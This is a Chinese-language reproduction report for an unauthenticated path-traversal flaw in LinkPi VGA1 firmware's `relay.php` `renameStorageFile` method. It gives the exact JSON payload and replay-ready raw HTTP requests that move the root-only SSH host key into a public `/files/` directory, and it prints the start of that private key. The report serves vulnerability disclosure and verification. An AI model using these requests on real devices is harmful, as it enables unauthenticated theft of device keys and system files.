# VULN-relay-renamestorage-oldname-traversal —— LinkPi VGA1 20260930 `/link/relay.php` → `Link\Ctx\Root::renameStorageFile` 未认证 `oldName` 路径穿越（任意文件移入 `/root/usb` → `/files/` 未认证读回，泄露 root-only SSH 主机私钥 `/usr/local/etc/ssh_host_rsa_key`）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi VGA1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`）
- 组件：`/link/webflex/link/relay.php` → `/link/webflex/link/ctx/root.php` `Link\Ctx\Root::renameStorageFile()`（第 293–312 行）
- 根因：
  - `renameStorageFile()` 对 `dir` 走 `resolveUsbPath()`（拒绝 `..`），对 `newName` 检查 `/`、`\`、`..`，却把 `oldName` 原样拼进路径：`$oldPath = $dir . '/' . $oldName;`（`root.php` 第 303 行），未做任何校验。
  - `oldName` 里的 `../../` 逃出 `/root/usb`，`rename()` 以 root（php-fpm `-R`）把任意文件搬进 `/root/usb/`；nginx `location /files/ { alias /root/usb/; autoindex on; autoindex_format json; }`（`web.conf` / `default.conf` 第 117 行）把该目录未认证挂到 80 端口，于是「移动」即「读取」。
- 触发：未认证 `POST /link/relay.php`，JSON body `{"url":"root/renameStorageFile","data":{"dir":"","oldName":"../../usr/local/etc/ssh_host_rsa_key","newName":"<probe>.key"}}`：主机私钥被移到 `/root/usb/<probe>.key`，随后 `GET /files/<probe>.key` 直接读回。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` → 302 `/login.php`；触发前 `GET /files/<probe>.key` → 404；`dir="../.."` → `{"status":"error","msg":"参数错误"}`（`dir` 的守卫有效）；不存在的 `oldName` → `文件不存在`。
  - 触发：`oldName="../../usr/local/etc/ssh_host_rsa_key"` → `{"status":"success","msg":"重命名成功"}`。
  - 读回：`GET /files/<probe>.key` → 200，`-----BEGIN RSA PRIVATE KEY-----`（1.6 KB，固件里 0600 root-only 的 SSH 主机私钥）；`GET /files/`（autoindex JSON）列出该文件；触发后 `GET /dashboard.php` 仍 302。
- 证据：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧，sha256 `df1b35a421e98601d3ada33df9b9f1005e47ef92cfe07feb41533614e7c7c7c8`）、`poc/VULN-relay-renamestorage-oldname-traversal.py`、本报告
- 估计严重度：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N；CWE-22/23）

## 2. 前置条件与边界

- 需要的配置：无（`service.json` php/nginx 默认开启；`/root/usb` 目录由 `init/filesystem.sh` / 镜像 `entry.sh` 建，nginx `/files/` alias 默认存在）。触发条件：访问 Web 端口 80；`relay.php` 在 web root 下，nginx `location ~\.php$` 可达。不依赖会话、不依赖 Digest、不依赖 U 盘插入。
- 影响边界：**读**（把目标文件搬进 `/root/usb` 后经 `/files/<name>` 下载）与**移**（被搬走的文件离开原位置，`I:L`）；`newName` 禁止 `/` 与 `..`，本方法无法还原、也不能直接写 webroot，因此不是 RCE 链。与 `VULN-relay-updaterecordfilesname-traversal-rce`（`updateRecordFilesName` 的 `newName` 穿越把目录移进 webroot 得 RCE）是同文件不同方法、不同方向的两个缺陷。
- VGA1 特有：`/root/.ssh/` 只有 `known_hosts`（无 `id_rsa`）；`/etc/shadow` 存在（0400 root-only，同原语可达的等价目标）；SSH 主机密钥在 `/usr/local/etc/ssh_host_{rsa,ecdsa,ed25519,dsa}_key`（0600 root-only），本条以 `ssh_host_rsa_key`（1.6 KB，`BEGIN RSA PRIVATE KEY`）为读回证据（与 C3531DV200 交付同一目标文件）。
- 源码同源：`link/webflex/link/ctx/root.php` sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`，与 ENC1 / ENC2 / ENC9 / C3531DV200 20260930 逐字节一致；`renameStorageFile()` 第 293–312 行一致。上一轮 ENC1/ENC2 报告把 `renameStorageFile` 归到「都走 `resolveUsbPath()`，会拒绝 `..`」一栏（实际只覆盖 `dir`，漏了 `oldName`），本条更正。
- 本轮实测只在一次性实验室容器内进行（每次 `docker run` 新容器；被搬走的 `ssh_host_rsa_key` 随容器销毁），未在真机上复现。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-vga1-20260930.zip`（234,660,420 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-vga1-20260930.zip`，
  Last-Modified Thu, 29 Oct 2026 08:32:54 GMT）
  - zip sha256：`e3914a821e56a468ccffafce7da6acae6bda90a7795881543c34b8511fe8b1e3`
  - zip 内：`rootfs.ext4`（462,552,336 字节，**Android sparse v1.0**，sha256 `6e629fff14a456eb4b2c97ef7440843eccfca9c484cf816ec444fd4b009d75f4`）、
    `record.ext4`（104,797,676 字节，**Android sparse v1.0**，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `kernel`（4,645,761 字节，sha256 `ba8ce8d95a5493140a17e140fc34bf342b9d081f869a99717c62ce944c58fb17`）、
    `u-boot.bin`（512,662 字节，sha256 `56b9398bc103b4537cbd4451622614f894e0682ff5ac847945bf483ee309296d`）、
    `config`（959 字节）、`logo.bin/jpg`、`lcd.bin`、`led.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=ss524v100`，`gpio=gpio12_5`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `09453b18c7169bf3a4d70c8c2b642dac8bacc4c2ca03036faade69f9d5c8083f`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 3411 个文件。
    注：`var/run/crond.reboot` 在 ext4 中为 mode 000（root 所有），宿主用户无法 stat/打包（docker build 报
    xattr permission denied），仅对这一份 extracted 副本 `chmod 400` 后构建；其余文件未改。
  - Web 文件核对：`/link/webflex`（499 个文件）、`/usr/nginx/conf`（24 个文件）与 ENC1 / C3531DV200 20260930
    逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/ctx/root.php` sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`。
  - 与 ENC1 / C3531DV200 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）外一致（C3531DV200 里的 3 个 `.swp` 在 VGA1 不存在）；`/link/bin` 24 个文件，
    含 `Monitor`（C3531DV200 无）与 `IT6630`，全部为 ARM32 重新编译；
    BusyBox 为 **v1.31.1**（2022-12-19 05:25:31 PST；ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，C3531DV200 为
    1.30.1，AHD01 为 1.34.1）；PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-vga1:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（ARM32 EABI5，glibc 2.29 armhf，`/lib/ld-linux-armhf.so.3`）；
    ARM32 厂商二进制在本 linux/arm64 容器经 binfmt/qemu 执行，厂商 php-fpm、nginx 及每条报告临时拉起的
    daemon 均显式用 `qemu-arm-static` 运行；`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 厂商 `/etc/profile` 设 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`（rootfs 的 glibc 无 `ld.so.cache`，
    不设则 php-fpm 找不到 `libonig.so.5` 等）；entry.sh 同样 export。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`qemu-arm-static /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `qemu-arm-static /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.31.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200 且带 `<title>LinkPi</title>`；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：ARM32 EABI5（glibc 2.29 armhf），ENC1 为 ARM32 uClibc；C3531DV200 为 aarch64 glibc 2.29。
  2. 机型配置：`group.json` `type`=VGA1；`hardware.json` `fac`/`model`=VGA1、`chip`=SS524V100、
     `function.remote`=true、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio12_5`、
     `mux`=`bspmm 0x10FF0114 0x1001`、`index`=101；`config.json` 35,433 字节。
  3. `/link/bin/Monitor` 存在（`/RPC6`→127.0.0.1:7020），只注册 `remote` 一个对象；JSON-RPC 空指针条目经 `/RPC6`。
  4. BusyBox v1.31.1（与 ENC1V3 相同）→ 影响 `uploadPatch.php` 的 tar 符号链接行为：VGA1 上 tar 拒绝创建
     符号链接（`can't create symlink`）。
  5. 本轮 22 条 VULN 核验结果（20 条从 ENC1 迁移 + 2 条新发现：`VULN-relay-devmode-nginxconf-rce`、`VULN-jsonrpc-null-deref-netmanager-dos`）见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_vga1_20260930 linkpi-vga1:20260930
PORT=$(docker port linkpi_vga1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-renamestorage-oldname-traversal.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-renamestorage-oldname-traversal \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /files/rn_5eff7740.key` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 71 | `GET /files/rn_5eff7740.key` | 200 | 1679 |
| 83 | `GET /files/` | 200 |  |
| 95 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=04c83ec3d0f61909f48dad36b6b9b7e2; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /files/rn_<hex>.key` → 404

```http
GET /files/rn_5eff7740.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：`POST /link/relay.php` → `root/renameStorageFile`，`dir="../.."` → 参数错误（`resolveUsbPath` 拒绝 `dir` 里的 `..`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_5eff7740.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5a8faf9aa59108bf848ecaf152bea3ad; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 4 步：对照：同方法，不存在的 `oldName` → 文件不存在

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 115
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "no_such_dd4c397e", "newName": "rn_5eff7740.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=9a7b882eb5d29d9d6ab630e5cd368650; path=/

{
    "data": "",
    "status": "error",
    "msg": "文件不存在"
}
```

### 第 5 步：触发：`POST /link/relay.php` → `root/renameStorageFile`，`oldName="../../usr/local/etc/ssh_host_rsa_key"`（`oldName` 无校验）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 135
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "../../usr/local/etc/ssh_host_rsa_key", "newName": "rn_5eff7740.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=b1d3a66e0202512396b50d8215049e6d; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /files/rn_<hex>.key` → 200，`-----BEGIN RSA PRIVATE KEY-----`（root-only 主机私钥）

```http
GET /files/rn_5eff7740.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAnm7/c99o4B3jN5nzPCVn8+A11+d2zKurCeUIqLRgiqZPxVcJ
JGjwWtbQg69nHG3oZwHGQwqGiboN7EZLkqYEI6VZX9rin62pTHn7O1Zg/QGZqcKN
tN6FlRDFjbOvN2cLG5MIYCjZZwwUCLeHZyOEDZ6A3+OSXscl9TEiJmg+atlB72/S
Z5AGOro7hRpm4N61UYn19vmyaDg7d6IPDjt+lLZ5O5v9zznbJVybeaW5ZnkkZ5ND
R5VG3jf0oplBiOBsFRj1yVjuYyKZ…
```

### 第 7 步：读回：`GET /files/`（autoindex JSON）已列出 `rn_<hex>.key`

```http
GET /files/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"rn_5eff7740.key", "type":"file", "mtime":"Sun, 23 Jun 2019 02:19:35 GMT", "size":1679 }
]
```

### 第 8 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层未受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0b5b63712ff9ea1a2fb1c2c1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=8efc08e4604cd8f8ec9a6e66268ae228; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-renamestorage-oldname-traversal.pcap`：**102 帧**；sha256 `df1b35a421e98601d3ada33df9b9f1005e47ef92cfe07feb41533614e7c7c7c8`
- nonce：`RV-0b5b63712ff9ea1a2fb1c2c1`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57713`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /files/rn_5eff7740.key -> 404 before trigger: HTTP 404` |
| PASS | `control: relay root/renameStorageFile with '..' in dir is rejected: HTTP 200 status='error' msg='参数错误'` |
| PASS | `control: relay root/renameStorageFile with a non-existent oldName is rejected: HTTP 200 status='error' msg='文件不存在'` |
| PASS | `trigger: relay root/renameStorageFile oldName='../../usr/local/etc/ssh_host_rsa_key' -> moved into /root/usb: HTTP 200 body[:120]='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /files/rn_5eff7740.key -> 200, device SSH host private key (root-only 0600 in rootfs): HTTP 200 body[:60]='-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'` |
| PASS | `readback: GET /files/ (autoindex) now lists rn_5eff7740.key: HTTP 200 probe_in_listing=True` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机 USB 挂载点行为（容器里 `/root/usb` 为本地目录）。
- 把 `/usr/local/etc/ssh_host_*_key` 其它密钥、`/var/spool/cron/crontabs/root` 等一并搬出（同一原语，不重复取证）。
- 用本方法把文件还原回原位置（`newName` 禁止 `/` 与 `..`）；未评估在真机上搬走主机密钥对 SSH 登录的实际影响。
- 移动目录的情形（`rename()` 对目录同样生效，如把 `/link/webflex` 整目录搬走属破坏性测试，未做）。
- 来源地址（`REMOTE_ADDR`）取证：该接口不返回客户端地址；pcap 显示请求经 Docker 发布端口进入容器（宿主侧 127.0.0.1:<port>）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC9 同源交付（新挖掘出处、同一根因、以 `/root/.ssh/id_rsa` 取证）：`/Users/xuan/SEC/chat/linkpi_enc9_20260930/REPORT-VULN-relay-renamestorage-oldname-traversal.md`
- 同入口的其它 `Link\Ctx\Root` 缺陷（本交付内）：`VULN-relay-updaterecordfilesname-traversal-rce`（`updateRecordFilesName` 的 `newName` 穿越 → RCE）、`VULN-relay-ctx-cmdinj-multi`（`delRecordFile` / `changeFacType` 等命令注入）。
- 固件原始文件：`link/webflex/link/ctx/root.php`（sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`）、`link/webflex/link/relay.php`、`usr/nginx/conf/web.conf`。
